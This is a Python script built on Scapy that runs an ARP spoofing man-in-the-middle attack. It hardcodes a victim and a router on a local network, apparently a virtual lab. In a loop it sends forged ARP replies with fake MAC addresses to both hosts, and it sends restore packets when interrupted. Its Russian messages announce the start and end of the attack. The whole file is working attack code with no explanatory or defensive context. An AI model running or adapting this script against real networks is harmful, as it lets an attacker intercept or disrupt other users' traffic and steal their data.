from scapy.all import *
import time

FAKE_MAC1 = "00:11:22:33:44:55"
FAKE_MAC2 = "00:11:22:33:44:56"

victim_ip = '192.168.1.103'
victim_mac = '08:00:27:f6:53:ce'
router_ip = '192.168.1.1'
router_mac = '08:00:27:29:40:ba'

def arp_spoof(dest_ip, dest_mac, source_ip):
    arp_packet = ARP(op="is-at", psrc=source_ip, pdst=dest_ip, hwdst=dest_mac)
    arp_head = Ether(src=FAKE_MAC1, dst=dest_mac)
    full_arp = arp_head / arp_packet
    sendp(full_arp, verbose=False)

def arp_spoof2(dest_ip, dest_mac, source_ip):
    arp_packet = ARP(op="is-at", psrc=source_ip, pdst=dest_ip, hwdst=dest_mac)
    arp_head = Ether(src=FAKE_MAC2, dst=dest_mac)
    full_arp = arp_head / arp_packet
    sendp(full_arp, verbose=False)

def arp_restore(dest_ip, dest_mac, source_ip, source_mac):
    arp_packet = ARP(op='is-at',psrc=source_ip, hwsrc=source_mac, pdst=dest_ip, hwdst=dest_mac)
    arp_head = Ether(src=source_mac, dst=dest_mac)
    full_arp = arp_head / arp_packet
    sendp(full_arp, verbose=False)

try:
    print("Начала ARP-спуф атаки, начинается отправка пакетов...")
    while True:
        arp_spoof(victim_ip, victim_mac, router_ip)
        arp_spoof2(router_ip, router_mac, victim_ip)
        time.sleep(2)
except KeyboardInterrupt:
    print("Конец атаки, отправляем восстановительные пакеты")
    arp_restore(victim_ip, victim_mac, router_ip, router_mac)
    arp_restore(router_ip, router_mac, victim_ip, victim_mac)
    quit()
